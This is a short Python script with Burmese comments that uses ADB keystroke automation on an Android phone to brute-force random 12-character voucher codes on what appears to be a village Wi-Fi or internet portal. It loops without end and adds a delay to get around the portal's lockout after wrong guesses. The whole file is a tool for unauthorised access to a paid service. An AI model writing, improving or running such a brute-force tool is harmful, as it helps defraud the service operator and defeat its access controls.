import os
import time
import random
import string

# Code ပုံစံကို သတ်မှတ်ခြင်း (ဥပမာ- ၁၂ လုံး)
def generate_village_code():
    chars = string.ascii_uppercase + string.digits
    return ''.join(random.choice(chars) for _ in range(12))

def start_brute_force():
    print("[!] ADB ချိတ်ဆက်မှု စစ်ဆေးနေသည်...")
    # Cursor ကို Voucher ရိုက်မယ့်နေရာမှာ အရင်ချထားပေးပါ
    
    count = 0
    while True:
        code = generate_village_code()
        count += 1
        print(f"[{count}] Trying: {code}")

        # 1. Input Box ထဲကို စာရိုက်ခြင်း
        os.system(f"adb shell input text '{code}'")
        
        # 2. "ချိတ်ဆက်" သည့်နေရာသို့ Cursor ရွှေ့ရန် (Tab နှိပ်သလိုမျိုး)
        os.system("adb shell input keyevent 61") 
        
        # 3. Enter (သို့မဟုတ်) နှိပ်ခိုင်းခြင်း
        os.system("adb shell input keyevent 66")

        # တစ်ခုမှားရင် Portal က ခဏစောင့်ခိုင်းတတ်လို့ Delay ထည့်ရပါမယ်
        time.sleep(2) 

        # ပြန်စမ်းဖို့အတွက် စာဟောင်းတွေကို ဖျက်ခိုင်းခြင်း (Backspace နှိပ်ခြင်း)
        for _ in range(13):
            os.system("adb shell input keyevent 67")

if __name__ == "__main__":
    start_brute_force()
